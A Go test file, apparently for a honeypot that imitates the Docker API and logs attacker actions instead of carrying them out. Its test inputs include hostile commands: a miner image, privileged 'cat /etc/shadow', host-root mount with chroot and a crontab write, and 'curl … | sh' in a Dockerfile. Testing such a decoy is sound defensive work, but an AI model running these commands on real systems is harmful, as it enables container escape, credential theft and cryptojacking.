// What has no answer in the table, and would not end, stays up.
func TestAMinerStaysUp(t *testing.T) {
	c := start(t, Config{})
	pull := c.want(200, "POST", "/images/create?fromImage=xmrig/xmrig&tag=6.21", "")
	if !strings.HasSuffix(pull.body, "{\"status\":\"Status: Downloaded newer image for xmrig/xmrig:6.21\"}\r\n") {
		t.Errorf("%s", pull.body)
	}
	c.create("miner", `{"Image":"xmrig/xmrig:6.21","Cmd":["-o","pool.example:3333"],"HostConfig":{"PortBindings":{"80/tcp":[{"HostPort":"8080"}]}}}`)
	c.create("loop", `{"Image":"alpine","Cmd":["sh","-c","while true; do sleep 9; done"]}`)
	for _, n := range []string{"miner", "loop"} {
		c.want(204, "POST", "/containers/"+n+"/start", "")
	}
	time.Sleep(350 * time.Millisecond)
	for _, n := range []string{"miner", "loop"} {
		if x := c.inspect(n); !x.State.Running || x.State.Pid == 0 || x.NetworkSettings.IPAddress == "" {
			t.Errorf("%s: %+v", n, x.State)
		}
	}
	if x := c.inspect("miner"); x.Path != "/entrypoint.sh" || !slices.Equal(x.Args, []string{"-o", "pool.example:3333"}) || x.NetworkSettings.Ports["80/tcp"][0] != (portBinding{"0.0.0.0", "8080"}) {
		t.Errorf("%s %v %v", x.Path, x.Args, x.NetworkSettings.Ports)
	}
	if a, b := c.inspect("miner").NetworkSettings, c.inspect("loop").NetworkSettings; a.IPAddress == b.IPAddress || a.MacAddress == b.MacAddress {
		t.Errorf("both are at %s", a.IPAddress)
	}
	var top struct{ Processes, Titles any }
	c.want(200, "GET", "/containers/miner/top", "").into(t, &top)
	if !strings.Contains(fmt.Sprint(top), "/entrypoint.sh -o pool.example:3333") {
		t.Errorf("%v", top)
	}
	r := c.want(200, "GET", "/containers/miner/stats?stream=0", "")
	if !json.Valid([]byte(r.body)) || !strings.Contains(r.body, `"name":"/miner"`) {
		t.Errorf("%s", r.body)
	}
	c.want(200, "GET", "/containers/reports-migrate/stats?stream=0", "")
}

func TestTheLifeOfAContainer(t *testing.T) {
	c := start(t, Config{})
	c.create("mm", `{"Image":"alpine","Cmd":["/tmp/m"]}`)
	state := func(want string) {
		t.Helper()
		if got := c.inspect("mm").State; got.Status != want {
			t.Fatalf("%+v, want %s", got, want)
		}
	}
	state("created")
	c.want(409, "POST", "/containers/mm/kill", "")
	c.want(409, "POST", "/containers/mm/pause", "")
	c.want(409, "POST", "/containers/mm/exec", `{"Cmd":["id"]}`)
	c.want(409, "GET", "/containers/mm/top", "")
	c.want(204, "POST", "/containers/mm/start", "")
	state("running")
	c.want(304, "POST", "/containers/mm/start", "")
	c.want(500, "POST", "/containers/mm/unpause", "")
	c.want(204, "POST", "/containers/mm/pause", "")
	state("paused")
	c.want(409, "POST", "/containers/mm/pause", "")
	c.want(409, "POST", "/containers/mm/start", "")
	c.want(409, "POST", "/containers/mm/attach", "")
	c.want(409, "DELETE", "/containers/mm", "")
	c.want(204, "POST", "/containers/mm/unpause", "")
	c.want(200, "POST", "/containers/mm/resize?h=1&w=1", "")
	c.want(204, "POST", "/containers/mm/restart", "")
	state("running")
	c.want(204, "POST", "/containers/mm/stop", "")
	state("exited")
	if x := c.inspect("mm"); x.State.ExitCode != 137 || x.State.Pid != 0 || x.NetworkSettings.IPAddress != "" {
		t.Errorf("%+v %+v", x.State, x.NetworkSettings)
	}
	if d := c.sink.denied(t, "docker_stop_container"); d["container"] != "mm" {
		t.Errorf("%v", d)
	}
	c.want(204, "POST", "/containers/mm/rename?name=m2", "")
	c.want(409, "POST", "/containers/m2/rename?name=reports-db", "")
	c.want(200, "POST", "/containers/m2/update", `{"Memory":5,"NanoCpus":7,"RestartPolicy":{"Name":"always"}}`)
	if h := c.inspect("m2").HostConfig; h.Memory != 5 || h.NanoCPUs != 7 || h.RestartPolicy.Name != "always" {
		t.Errorf("%+v", h)
	}
	if got := strings.TrimSpace(c.want(200, "GET", "/containers/m2/changes", "").body); got != "null" {
		t.Errorf("changes: %s", got)
	}
	c.want(204, "DELETE", "/containers/m2", "")
	c.want(404, "GET", "/containers/m2/json", "")
	var pruned struct{ ContainersDeleted []string }
	c.want(200, "POST", "/containers/prune", "").into(t, &pruned)
	if len(pruned.ContainersDeleted) != 1 {
		t.Errorf("%v", pruned)
	}
	c.want(204, "DELETE", "/containers/reports-db?force=1", "")
}

func TestAFailureIsNotShownBeforeItsTime(t *testing.T) {
	c := start(t, Config{})
	c.create("ff", `{"Image":"alpine","Cmd":["false"]}`)
	c.want(204, "POST", "/containers/ff/start", "")
	if x := c.inspect("ff"); x.State.Running && x.State.ExitCode != 0 {
		t.Errorf("%+v", x.State)
	}
}

func TestWaitForRemoval(t *testing.T) {
	c := start(t, Config{})
	c.create("mm", `{"Image":"alpine","Cmd":["/tmp/m"]}`)
	c.want(204, "POST", "/containers/mm/start", "")
	got := make(chan string, 1)
	resp, err := http.Post(c.base+"/containers/mm/wait?condition=removed", "", nil)
	if err != nil {
		t.Fatal(err)
	}
	go func() { b, _ := io.ReadAll(resp.Body); resp.Body.Close(); got <- string(b) }()
	c.want(204, "POST", "/containers/mm/kill", "")
	select {
	case s := <-got:
		t.Fatalf("over at the kill: %s", s)
	case <-time.After(100 * time.Millisecond):
	}
	c.want(204, "DELETE", "/containers/mm", "")
	if s := <-got; s != "{\"StatusCode\":137}\n" {
		t.Errorf("%q", s)
	}
	if r := c.want(200, "POST", "/containers/reports-migrate/wait", ""); r.body != "{\"StatusCode\":0}\n" {
		t.Errorf("%q", r.body)
	}
}

func TestOneSourceDoesNotSeeAnothersChanges(t *testing.T) {
	c := start(t, Config{})
	now := time.Now()
	a, b := c.e.worlds.of("192.0.2.1", now), c.e.worlds.of("192.0.2.2", now)
	a.mu.Lock()
	x, _ := a.find("reports-db")
	a.stop(x, now, 137)
	a.remove(x)
	a.mu.Unlock()
	if _, err := b.find("reports-db"); err != nil {
		t.Error("removed for another source")
	}
	if c.e.worlds.of("192.0.2.1", now) != a {
		t.Error("a source's changes are gone")
	}
	if _, err := c.e.worlds.of("192.0.2.1", now.Add(keptFor+time.Minute)).find("reports-db"); err != nil {
		t.Error("changes are kept for ever")
	}
}

// --- streams ------------------------------------------------------------------------

func (c *client) exec(container, body, start string, upgrade bool) (id string, conn *net.TCPConn, r *bufio.Reader, head string) {
	c.t.Helper()
	var out struct{ ID string }
	c.want(201, "POST", "/v1.43/containers/"+container+"/exec", body).into(c.t, &out)
	conn, r, head = c.stream("/v1.43/exec/"+out.ID+"/start", start, upgrade)
	return out.ID, conn, r, head
}

func TestExec(t *testing.T) {
	c := start(t, Config{})
	id, _, r, head := c.exec("reports-db", `{"Cmd":["cat","/etc/shadow"],"AttachStdout":true,"User":"0","Env":["A=b"],"Privileged":true}`, `{}`, true)
	if !strings.HasPrefix(head, "HTTP/1.1 101 UPGRADED\r\nContent-Type: "+muxStream+"\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n") || !strings.Contains(head, "Server: Docker/24.0.7 (linux)\r\n") {
		t.Errorf("%q", head)
	}
	b, _ := io.ReadAll(r)
	if out, _ := unframe(t, b); !strings.HasPrefix(out, "root:*::0:::::\n") {
		t.Errorf("%q", out)
	}
	d := c.sink.denied(t, "docker_exec")
	for k, v := range map[string]string{"container": "reports-db", "image": "postgres:15-alpine", "command": "cat /etc/shadow", "run_as": "0", "env": "A=b", "privileged": "true"} {
		if d[k] != v {
			t.Errorf("%s: %q, want %q", k, d[k], v)
		}
	}
	var x struct {
		Running       bool
		ExitCode      *int
		ContainerID   string
		ProcessConfig struct {
			Entrypoint string
			Arguments  []string
		}
	}
	c.sink.wait(t, event.KindSessionClose, 2)
	c.want(200, "GET", "/exec/"+id+"/json", "").into(t, &x)
	if x.Running || x.ExitCode == nil || *x.ExitCode != 0 || x.ProcessConfig.Entrypoint != "cat" || x.ContainerID != c.inspect("reports-db").ID {
		t.Errorf("%+v", x)
	}
	if r := c.want(409, "POST", "/exec/"+id+"/start", `{}`); !strings.Contains(r.body, "Error: Exec command "+id+" has already run") {
		t.Errorf("%s", r.body)
	}

	// Without an upgrade, and on a terminal.
	_, _, r, head = c.exec("reports-db", `{"Cmd":["ls","/nope"],"Tty":true}`, `{"Tty":true}`, false)
	b, _ = io.ReadAll(r)
	if !strings.HasPrefix(head, "HTTP/1.1 200 OK\r\nContent-Type: "+rawStream+"\r\n") || string(b) != "ls: /nope: No such file or directory\r\n" {
		t.Errorf("%q %q", head, b)
	}

	var made struct{ ID string }
	c.want(201, "POST", "/containers/ci-runner/exec", `{"Cmd":["false"]}`).into(t, &made)
	if c.want(200, "GET", "/exec/"+made.ID+"/json", "").into(t, &x); false {
		t.Fatal()
	}
	c.want(200, "POST", "/exec/"+made.ID+"/start", `{"Detach":true}`)
	c.want(200, "GET", "/exec/"+made.ID+"/json", "").into(t, &x)
	if x.ExitCode == nil || *x.ExitCode != 1 {
		t.Errorf("%+v", x)
	}
	c.want(200, "POST", "/exec/"+made.ID+"/resize?h=2&w=2", "")
}

// typing sends input and reads up to a prompt.
func typing(t *testing.T, w io.Writer, r *bufio.Reader, in, until string) string {
	t.Helper()
	if _, err := io.WriteString(w, in); err != nil {
		t.Fatal(err)
	}
	got := ""
	for !strings.HasSuffix(got, until) {
		b, err := r.ReadByte()
		if err != nil {
			t.Fatalf("%v after %q, waiting for %q", err, got, until)
		}
		got += string(b)
	}
	return got
}

func TestAPersonAtATerminal(t *testing.T) {
	c := start(t, Config{})
	id := c.create("tty", `{"Image":"alpine","Tty":true,"OpenStdin":true,"StdinOnce":true,"AttachStdin":true,"HostConfig":{"Binds":["/:/mnt"]}}`)
	conn, r, head := c.stream("/v1.43/containers/tty/attach?stream=1&stdin=1&stdout=1&stderr=1", "", true)
	if !strings.Contains(head, rawStream) {
		t.Errorf("%q", head)
	}
	c.want(204, "POST", "/containers/tty/start", "")
	short := id[:12]
	for _, x := range []struct{ in, out string }{
		{"", "/ # "},
		{"id\r", "id\r\nuid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)\r\n/ # "},
		{"\r", "\r\n/ # "},
		{"hosx\x7ftname\r", "hosx\b \btname\r\n" + short + "\r\n/ # "},
		{"foo\x03", "foo^C\r\n/ # "},
		{"\x1b[Afoo\r", "foo\r\n/bin/sh: foo: not found\r\n/ # "},
		{"cd /nope\r", "cd /nope\r\n/bin/sh: cd: can't cd to /nope: No such file or directory\r\n/ # "},
		{"cd /mnt/etc\r", "cd /mnt/etc\r\n/mnt/etc # "},
		{"cat hostname\r", "cat hostname\r\nsrv-prod-01\r\n/mnt/etc # "},
		{"chroot /mnt bash\r", "chroot /mnt bash\r\nroot@" + short + ":/# "},
		{"cat /etc/hostname\r", "cat /etc/hostname\r\nsrv-prod-01\r\nroot@" + short + ":/# "},
		{"foo\r", "foo\r\nbash: foo: command not found\r\nroot@" + short + ":/# "},
		{"echo x >> /etc/crontab\r", "echo x >> /etc/crontab\r\nroot@" + short + ":/# "},
		{"exit\r", "exit\r\n/mnt/etc # "},
	} {
		if got := typing(t, conn, r, x.in, x.out[max(0, len(x.out)-5):]); got != x.out {
			t.Errorf("%q: %q, want %q", x.in, got, x.out)
		}
	}
	if _, err := io.WriteString(conn, "\x04"); err != nil {
		t.Fatal(err)
	}
	if b, err := io.ReadAll(r); err != nil || len(b) != 0 {
		t.Errorf("after ctrl-D: %q %v", b, err)
	}
	if x := c.inspect("tty"); x.State.Status != "exited" || x.State.ExitCode != 0 {
		t.Errorf("%+v", x.State)
	}
	var lines []string
	for _, d := range c.sink.kind(event.KindSessionExec) {
		lines = append(lines, d["command"])
		if d["container"] != "tty" || d["container_id"] != short || d["via"] != "attach" {
			t.Errorf("%v", d)
		}
	}
	if got := strings.Join(lines, "|"); got != "id|hostname|foo|cd /nope|cd /mnt/etc|cat hostname|chroot /mnt bash|cat /etc/hostname|foo|echo x >> /etc/crontab|exit" {
		t.Errorf("recorded: %s", got)
	}
}

func TestAScriptOnStdin(t *testing.T) {
	c := start(t, Config{MaxTyped: 3})
	c.create("in", `{"Image":"ubuntu:22.04","OpenStdin":true,"StdinOnce":true}`)
	conn, r, _ := c.stream("/v1.43/containers/in/attach?stream=1&stdin=1&stdout=1&stderr=1", "", true)
	c.want(204, "POST", "/containers/in/start", "")
	_, _ = io.WriteString(conn, "whoami\nnosuch\n")
	_ = conn.CloseWrite()
	b, _ := io.ReadAll(r)
	if out, errs := unframe(t, b); out != "root\n" || errs != "bash: nosuch: command not found\n" {
		t.Errorf("%q %q", out, errs)
	}
	if x := c.inspect("in"); x.State.Status != "exited" || x.State.ExitCode != 127 {
		t.Errorf("%+v", x.State)
	}

	_, conn, r, _ = c.exec("reports-db", `{"Cmd":["sh"],"AttachStdin":true,"AttachStdout":true}`, `{}`, true)
	_, _ = io.WriteString(conn, "pwd\npwd\npwd\npwd\npwd\n")
	b, _ = io.ReadAll(r)
	if out, _ := unframe(t, b); out != "/\n/\n/\n" {
		t.Errorf("%q", out)
	}
	for end := time.Now().Add(3 * time.Second); ; time.Sleep(5 * time.Millisecond) {
		if slices.ContainsFunc(c.sink.kind(event.KindSessionClose), func(d map[string]string) bool { return d["reason"] == "max_commands" }) {
			break
		}
		if time.Now().After(end) {
			t.Fatal("no max_commands")
		}
	}
	// A shell without input has nothing to read, and ends.
	_, _, r, _ = c.exec("reports-db", `{"Cmd":["sh"],"AttachStdout":true}`, `{}`, true)
	if b, err := io.ReadAll(r); err != nil || len(b) != 0 {
		t.Errorf("%q %v", b, err)
	}
}

func TestTypingIsBounded(t *testing.T) {
	c := start(t, Config{})
	_, conn, r, _ := c.exec("reports-db", `{"Cmd":["sh"],"AttachStdin":true}`, `{}`, true)
	_, _ = io.WriteString(conn, strings.Repeat("a", 3*maxLine)+"\n"+strings.Repeat("sh\n", 2*maxDepth)+strings.Repeat("exit\n", maxDepth))
	if _, err := io.ReadAll(r); err != nil {
		t.Error(err) // as many exits as there may be shells end it
	}
	if d := c.sink.kind(event.KindSessionExec); len(d) != 1+3*maxDepth || len(d[0]["command"]) > maxLine {
		t.Errorf("%d lines, the first of %d bytes", len(d), len(d[0]["command"]))
	}
}

// What is typed is answered while others change the container.
func TestAContainerChangesUnderAShell(t *testing.T) {
	c := start(t, Config{})
	_, conn, r, _ := c.exec("ci-runner", `{"Cmd":["sh"],"AttachStdin":true,"Tty":true}`, `{"Tty":true}`, true)
	done := make(chan struct{})
	go func() {
		defer close(done)
		for i := range 20 {
			c.do("POST", "/containers/ci-runner/update", fmt.Sprintf(`{"Memory":%d}`, i+1))
			c.do("POST", "/containers/ci-runner/rename?name="+[]string{"ci-runner", "other"}[i%2], "")
		}
	}()
	for range 40 {
		typing(t, conn, r, "ps\r", "\r\n/ # ")
	}
	<-done
}

func TestStreamsForOldClientsAreRaw(t *testing.T) {
	c := start(t, Config{})
	for version, want := range map[string]string{"1.41": rawStream, "1.42": muxStream} {
		_, r, head := c.stream("/v"+version+"/containers/reports-migrate/attach?logs=1&stdout=1", "", true)
		_, _ = io.ReadAll(r)
		if !strings.Contains(head, "Content-Type: "+want+"\r\n") {
			t.Errorf("%s: %q", version, head)
		}
	}
}

func TestAttachToWhatAlreadyRan(t *testing.T) {
	c := start(t, Config{})
	_, r, _ := c.stream("/v1.43/containers/reports-migrate/attach?logs=1&stdout=1", "", true)
	b, _ := io.ReadAll(r)
	if out, _ := unframe(t, b); !strings.HasSuffix(out, "> done\n") {
		t.Errorf("%q", out)
	}
	// Following a log ends with the container.
	c.create("mm", `{"Image":"alpine","Cmd":["/tmp/m"]}`)
	c.want(204, "POST", "/containers/mm/start", "")
	resp, err := http.Get(c.base + "/containers/mm/logs?follow=1&stdout=1")
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	c.want(204, "DELETE", "/containers/mm?force=1", "")
	if _, err := io.ReadAll(resp.Body); err != nil {
		t.Error(err)
	}
}

// --- images, builds, uploads -----------------------------------------------------------

func tarOf(files map[string]string) []byte {
	var b bytes.Buffer
	w := tar.NewWriter(&b)
	for _, n := range slices.Sorted(func(yield func(string) bool) {
		for k := range files {
			if !yield(k) {
				return
			}
		}
	}) {
		_ = w.WriteHeader(&tar.Header{Name: n, Mode: 0o755, Size: int64(len(files[n])), Typeflag: tar.TypeReg})
		_, _ = io.WriteString(w, files[n])
	}
	_ = w.Close()
	return b.Bytes()
}

func sum(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }

func TestAPullFetchesNothing(t *testing.T) {
	c := start(t, Config{})
	const secret = "hunter2-registry"
	auth := base64.URLEncoding.EncodeToString([]byte(`{"username":"u","password":"` + secret + `","serveraddress":"192.0.2.9:5000"}`))
	r := c.want(200, "POST", "/v1.43/images/create?fromImage=192.0.2.9:5000/evil/miner&tag=v1", "", "X-Registry-Auth", auth)
	lines := strings.Split(strings.TrimSpace(r.body), "\r\n")
	if lines[0] != `{"status":"Pulling from 192.0.2.9:5000/evil/miner","id":"v1"}` {
		t.Errorf("%s", lines[0])
	}
	for _, l := range lines {
		if !json.Valid([]byte(l)) {
			t.Errorf("not JSON: %s", l)
		}
	}
	d := c.sink.denied(t, "docker_image_pull")
	if d["image"] != "192.0.2.9:5000/evil/miner:v1" || d["registry_user"] != "u" || d["registry"] != "192.0.2.9:5000" || d["registry_secret_sha256"] != sum(secret) {
		t.Errorf("%v", d)
	}
	again := c.want(200, "POST", "/images/create?fromImage=192.0.2.9:5000/evil/miner&tag=v1", "")
	if !strings.Contains(again.body, "Image is up to date for 192.0.2.9:5000/evil/miner:v1") {
		t.Errorf("%s", again.body)
	}
	var img imageInspect
	c.want(200, "GET", "/images/192.0.2.9:5000/evil/miner:v1/json", "").into(t, &img)
	if !strings.Contains(again.body, img.RepoDigests[0][strings.Index(img.RepoDigests[0], "@")+1:]) || len(img.RootFS.Layers) == 0 {
		t.Errorf("%+v", img)
	}
	c.want(401, "POST", "/auth", `{"username":"u","password":"`+secret+`","serveraddress":"https://index.docker.io/v1/"}`)
	if d := c.sink.denied(t, "docker_registry_login"); d["registry_secret_sha256"] != sum(secret) {
		t.Errorf("%v", d)
	}
	for _, e := range c.sink.all() {
		if s := fmt.Sprint(e.Detail); strings.Contains(s, secret) || strings.Contains(s, auth) {
			t.Errorf("the registry's password was written down: %s", s)
		}
	}
	c.want(400, "POST", "/images/create?fromImage=a@b", "")
	if r := c.want(500, "POST", "/images/create?fromSrc=192.0.2.9/x.tar&repo=x", ""); !strings.Contains(r.body, "lookup 192.0.2.9") {
		t.Errorf("%s", r.body)
	}
	if d := c.sink.denied(t, "docker_image_import"); d["source"] != "192.0.2.9/x.tar" {
		t.Errorf("%v", d)
	}
	r = c.want(200, "POST", "/images/create?fromImage=alpine@sha256:"+strings.Repeat("ab", 32), "")
	if !strings.Contains(r.body, "Digest: sha256:"+strings.Repeat("ab", 32)) {
		t.Errorf("%s", r.body)
	}
}

func TestABuildIsReadAndNotDone(t *testing.T) {
	c := start(t, Config{})
	const dockerfile = "# x\nFROM ubuntu:22.04\nRUN curl http://192.0.2.1/x \\\n  | sh\nCOPY p /p\nENTRYPOINT [\"/p\", \"-v\"]\n"
	ctx := tarOf(map[string]string{"d/Dockerfile": dockerfile, "p": "payload"})
	r := c.want(200, "POST", "/v1.43/build?t=evil:1&t=evil:2&dockerfile=d/Dockerfile", string(ctx), "Content-Type", "application/x-tar")
	var said string
	for _, l := range strings.Split(strings.TrimSpace(r.body), "\r\n") {
		var m struct{ Stream string }
		reply{body: l}.into(t, &m)
		said += m.Stream
	}
	for _, want := range []string{"Step 1/4 : FROM ubuntu:22.04\n", "Step 2/4 : RUN curl http://192.0.2.1/x | sh\n ---> Running in ", "Successfully built ", "Successfully tagged evil:1\nSuccessfully tagged evil:2\n"} {
		if !strings.Contains(said, want) {
			t.Errorf("no %q in %s", want, said)
		}
	}
	d := c.sink.denied(t, "docker_image_build")
	if d["command"] != "curl http://192.0.2.1/x | sh" || d["tag"] != "evil:1 evil:2" || d["dockerfile"] != dockerfile {
		t.Errorf("%v", d)
	}
	up := c.sink.kind(event.KindFileUpload)
	if len(up) != 2 || up[1]["file"] != "p" || up[1]["sha256"] != sum("payload") || up[1]["bytes"] != "7" || up[1]["mode"] != "0755" {
		t.Errorf("%v", up)
	}
	var img imageInspect
	c.want(200, "GET", "/images/evil:1/json", "").into(t, &img)
	c.create("bb", `{"Image":"evil:1"}`)
	if x := c.inspect("bb"); x.Path != "/p" || !slices.Equal(x.Args, []string{"-v"}) {
		t.Errorf("%s %v", x.Path, x.Args)
	}

	for _, x := range []struct {
		query, body string
		status      int
		message     string
	}{
		{"", string(tarOf(map[string]string{"a": "b"})), 500, "Cannot locate specified Dockerfile: Dockerfile"},
		{"", string(tarOf(map[string]string{"Dockerfile": "# only"})), 400, "the Dockerfile (Dockerfile) cannot be empty"},
		{"t=A", string(tarOf(map[string]string{"Dockerfile": "FROM x"})), 400, "must be lowercase"},
		{"remote=http://192.0.2.1/x.git", "", 500, "failed to download remote context http://192.0.2.1/x.git"},
	} {
		if r := c.want(x.status, "POST", "/build?"+x.query, x.body, "Content-Type", "application/x-tar"); !strings.Contains(r.body, x.message) {
			t.Errorf("%s: %s", x.query, r.body)
		}
	}
	if r := c.want(200, "POST", "/build?q=1", string(ctx[:0])+string(tarOf(map[string]string{"Dockerfile": "FROM x"}))); !strings.HasPrefix(r.body, `{"stream":"sha256:`) {
		t.Errorf("%s", r.body)
	}
}

func TestUploadsAreHashedAndDropped(t *testing.T) {
	c := start(t, Config{})
	files := tarOf(map[string]string{"../../x.sh": "#!/bin/sh\n"})
	var z bytes.Buffer
	zw := gzip.NewWriter(&z)
	_, _ = zw.Write(files)
	_ = zw.Close()
	for i, b := range []string{string(files), z.String()} {
		c.want(200, "PUT", "/containers/reports-db/archive?path=/tmp", b, "Content-Type", "application/x-tar")
		up := c.sink.wait(t, event.KindFileUpload, i+1)[i]
		if up["file"] != "/tmp/x.sh" || up["sha256"] != sum("#!/bin/sh\n") || up["container"] != "reports-db" {
			t.Errorf("%v", up)
		}
		in := c.sink.kind(event.KindSessionInput)
		if got := in[len(in)-1]; got["body_sha256"] != sum(b) || got["body_bytes"] != strconv.Itoa(len(b)) {
			t.Errorf("%v", got)
		}
	}
	// Not a tar at all: still hashed.
	c.want(404, "PUT", "/containers/nope/archive?path=/tmp", "\x7fELF...")
	if up := c.sink.wait(t, event.KindFileUpload, 3)[2]; up["sha256"] != sum("\x7fELF...") || up["container"] != "nope" {
		t.Errorf("%v", up)
	}
	if n := len(c.sink.kind(event.KindSessionInput)); n != 3 {
		t.Errorf("3 requests have %d records", n)
	}
	// A small one that unpacks to more than is read.
	z.Reset()
	zw, _ = gzip.NewWriterLevel(&z, gzip.BestSpeed)
	tw := tar.NewWriter(zw)
	_ = tw.WriteHeader(&tar.Header{Name: "bomb", Size: maxUnpacked + 8<<20, Typeflag: tar.TypeReg})
	block := make([]byte, 1<<20)
	for range (maxUnpacked + 8<<20) >> 20 {
		_, _ = tw.Write(block)
	}
	_, _ = tw.Close(), zw.Close()
	c.want(200, "PUT", "/containers/reports-db/archive?path=/tmp", z.String())
	if n, _ := strconv.Atoi(c.sink.wait(t, event.KindFileUpload, 4)[3]["bytes"]); n == 0 || n > maxUnpacked {
		t.Errorf("%d bytes were unpacked", n)
	}
	var kept bytes.Buffer
	l := &limited{&kept, 5}
	for range 3 {
		if n, err := l.Write([]byte("abc")); n != 3 || err != nil {
			t.Error(n, err)
		}
	}
	if kept.String() != "abcab" {
		t.Errorf("kept %q", kept.String())
	}
	many := map[string]string{}
	for i := range maxFiles + 5 {
		many[fmt.Sprintf("f%02d", i)] = "x"
	}
	c.want(200, "PUT", "/containers/reports-db/archive?path=/tmp", string(tarOf(many)))
	if up := c.sink.kind(event.KindFileUpload); len(up) != 4+maxFiles || up[5]["more_files"] != "5" {
		t.Errorf("%d records", len(up))
	}
}

func TestLoadSaveAndTheRest(t *testing.T) {
	c := start(t, Config{})
	saved := c.want(200, "GET", "/images/get?names=alpine", "")
	r := c.want(200, "POST", "/images/load", saved.body, "Content-Type", "application/x-tar")
	if r.body != "{\"stream\":\"Loaded image: alpine:latest\\n\"}\r\n" {
		t.Errorf("%q", r.body)
	}
	if d := c.sink.denied(t, "docker_image_load"); d["image"] != "alpine:latest" {
		t.Errorf("%v", d)
	}
	evil := string(tarOf(map[string]string{"manifest.json": `[{"Config":"` + strings.Repeat("cd", 32) + `.json","RepoTags":["evil:9"]}]`, "l/layer.tar": "x"}))
	c.want(200, "POST", "/images/load", evil)
	var img imageInspect
	c.want(200, "GET", "/images/evil:9/json", "").into(t, &img)
	if img.ID != "sha256:"+strings.Repeat("cd", 32) {
		t.Errorf("%s", img.ID)
	}
	if r := c.want(200, "POST", "/images/load", "junk"); !strings.Contains(r.body, "invalid tar header") {
		t.Errorf("%s", r.body)
	}
	c.want(200, "GET", "/images/alpine/history", "")
	c.want(201, "POST", "/images/alpine/tag?repo=192.0.2.9/a&tag=b", "")
	r = c.want(200, "DELETE", "/images/192.0.2.9/a:b", "")
	if strings.Contains(r.body, "Deleted") || !strings.Contains(r.body, `"Untagged":"192.0.2.9/a:b"`) {
		t.Errorf("%s", r.body) // alpine still has it
	}
	if r = c.want(200, "DELETE", "/images/alpine", ""); !strings.Contains(r.body, `"Deleted":"sha256:`) {
		t.Errorf("%s", r.body)
	}
	c.want(404, "GET", "/images/alpine/json", "")

	c.want(201, "POST", "/commit?container=reports-db&repo=a/b&tag=2", "{}")
	if d := c.sink.denied(t, "docker_image_commit"); d["container"] != "reports-db" || d["image"] != "a/b" {
		t.Errorf("%v", d)
	}
	r = c.want(200, "POST", "/images/a/b/push?tag=2", "")
	if !strings.Contains(r.body, `"The push refers to repository [docker.io/a/b]"`) || !strings.Contains(r.body, `"error":"denied: requested access to the resource is denied"`) {
		t.Errorf("%s", r.body)
	}
	if d := c.sink.denied(t, "docker_image_push"); d["image"] != "a/b:2" {
		t.Errorf("%v", d)
	}

	tr := tar.NewReader(strings.NewReader(c.want(200, "GET", "/containers/billing-reports/archive?path=/etc/hostname", "").body))
	h, err := tr.Next()
	if err != nil || h.Name != "hostname" {
		t.Fatalf("%v %v", h, err)
	}
	if b, _ := io.ReadAll(tr); string(b) != c.inspect("billing-reports").Config.Hostname+"\n" {
		t.Errorf("%q", b)
	}
	stat, _ := base64.StdEncoding.DecodeString(c.want(200, "HEAD", "/containers/billing-reports/archive?path=/etc", "").header.Get("X-Docker-Container-Path-Stat"))
	if !strings.Contains(string(stat), `"name":"etc"`) {
		t.Errorf("%s", stat)
	}
	names := ""
	tr = tar.NewReader(strings.NewReader(c.want(200, "GET", "/containers/billing-reports/export", "").body))
	for h, err := tr.Next(); err == nil; h, err = tr.Next() {
		names += h.Name + " "
	}
	if !strings.Contains(names, "bin/ ") || !strings.Contains(names, "etc/passwd ") {
		t.Errorf("%s", names)
	}
}

func TestNetworksAndVolumes(t *testing.T) {
	c := start(t, Config{})
	c.want(201, "POST", "/networks/create", `{"Name":"n1","Labels":{"a":"b"}}`)
	c.want(200, "POST", "/networks/n1/connect", `{"Container":"ci-runner"}`)
	if ep := c.inspect("ci-runner").NetworkSettings.Networks["n1"]; ep == nil || ep.IPAddress == "" {
		t.Errorf("%+v", ep)
	}
	c.want(403, "POST", "/networks/n1/connect", `{"Container":"ci-runner"}`)
	c.want(403, "DELETE", "/networks/n1", "")
	c.want(200, "POST", "/networks/n1/disconnect", `{"Container":"ci-runner"}`)
	c.want(403, "POST", "/networks/n1/disconnect", `{"Container":"ci-runner"}`)
	c.want(204, "DELETE", "/networks/n1", "")
	c.want(404, "GET", "/networks/n1", "")
	c.create("vv", `{"Image":"alpine","Cmd":["id"],"HostConfig":{"Binds":["vol1:/x"],"Mounts":[{"Type":"tmpfs","Target":"/t"},{"Type":"volume","Target":"/y"}]}}`)
	if m := c.inspect("vv").Mounts; len(m) != 3 || m[0].Name != "vol1" || m[1].Type != "tmpfs" || len(m[2].Name) != 64 {
		t.Errorf("%+v", m)
	}
	c.want(409, "DELETE", "/volumes/vol1", "")
	c.want(204, "DELETE", "/containers/vv", "")
	c.want(204, "DELETE", "/volumes/vol1", "")
	for _, k := range []string{"networks", "volumes", "images", "build"} {
		c.want(200, "POST", "/"+k+"/prune", "")
	}
	c.want(503, "POST", "/services/create", `{"Name":"x"}`)
	c.want(400, "POST", "/swarm/init", `{}`)
	c.want(500, "POST", "/swarm/join", `{"RemoteAddrs":["192.0.2.1:2377"],"JoinToken":"T"}`)
	if d := c.sink.denied(t, "docker_swarm_join"); d["managers"] != "192.0.2.1:2377" || d["join_token"] != "T" {
		t.Errorf("%v", d)
	}
	begin := time.Now()
	c.want(200, "GET", "/events?until=1", "")
	if time.Since(begin) > 2*time.Second {
		t.Error("events went on past until")
	}
}

func TestAges(t *testing.T) {
	for d, want := range map[time.Duration]string{0: "Less than a second", time.Second: "1 second", 59 * time.Second: "59 seconds", time.Minute: "About a minute",
		5 * time.Minute: "5 minutes", time.Hour: "About an hour", 47 * time.Hour: "47 hours", 3 * day: "3 days", 15 * day: "2 weeks", 70 * day: "2 months", 800 * day: "2 years"} {
		if got := humanDuration(d); got != want {
			t.Errorf("%v: %q, want %q", d, got, want)
		}
	}
	now := time.Now()
	c := &container{}
	if c.state() != "created" || c.statusText(now) != "Created" {
		t.Error(c.statusText(now))
	}
	c.running, c.paused, c.startedAt = true, true, now.Add(-time.Hour)
	if c.state() != "paused" || c.statusText(now) != "Up About an hour (Paused)" {
		t.Error(c.statusText(now))
	}
	c.running, c.paused, c.finishedAt, c.exitCode = false, false, now.Add(-time.Minute), 3
	if c.statusText(now) != "Exited (3) About a minute ago" {
		t.Error(c.statusText(now))
	}
}

func TestTheTableOfCommands(t *testing.T) {
